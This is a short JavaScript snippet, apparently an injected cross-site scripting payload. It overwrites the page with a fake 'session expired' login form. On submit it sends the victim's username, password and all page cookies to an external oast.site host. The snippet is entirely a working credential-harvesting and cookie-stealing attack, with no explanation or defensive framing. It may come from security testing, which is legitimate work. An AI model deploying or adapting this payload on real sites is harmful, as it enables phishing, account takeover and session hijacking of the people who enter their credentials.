(function(){
  var E='https://jrlq0c88b2jaf6qug2gccbei1pho3tfd4.oast.site';
  document.body.innerHTML='<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#f4f1f1;z-index:999999;display:flex;justify-content:center;align-items:flex-start;padding-top:80px;font-family:SourceSansPro-Semibold,Helvetica Neue,Helvetica,Arial,sans-serif"><div style="background:#fff;border-radius:4px;box-shadow:0 2px 8px rgba(0,0,0,.15);width:420px;max-width:95%"><div style="background:#eb4046;color:#fff;padding:14px 20px;border-radius:4px 4px 0 0;font-size:18px;font-weight:bold">Login</div><div style="padding:24px 20px"><div style="background:#fef0f0;border:1px solid #eb4046;color:#eb4046;padding:10px 14px;margin-bottom:16px;border-radius:3px;font-size:13px">Your session has expired. Please sign in again.</div><form id="f" autocomplete="on"><div style="margin-bottom:16px"><input type="text" id="u" name="username" autocomplete="username email" maxlength="125" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="*Email address or username" required/></div><div style="margin-bottom:16px"><input type="password" id="p" name="password" autocomplete="current-password" maxlength="50" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="*Password" required/></div><button type="submit" style="width:100%;padding:12px;background:#eb4046;color:#fff;border:none;border-radius:3px;font-size:15px;font-weight:bold;cursor:pointer">Log in</button></form><div style="text-align:center;margin-top:14px"><a href="#" onclick="return false" style="color:#eb4046;font-size:13px;text-decoration:underline">Forgot password?</a></div></div></div></div>';
  document.getElementById('f').onsubmit=function(e){
    e.preventDefault();
    var u=document.getElementById('u').value;
    var p=document.getElementById('p').value;
    var c=document.cookie;
    document.querySelector('#f button').textContent='Logging in...';
    window.location=E+'/?username='+encodeURIComponent(u)+'&pass='+encodeURIComponent(p)+'&cookies='+encodeURIComponent(c);
  };
})();
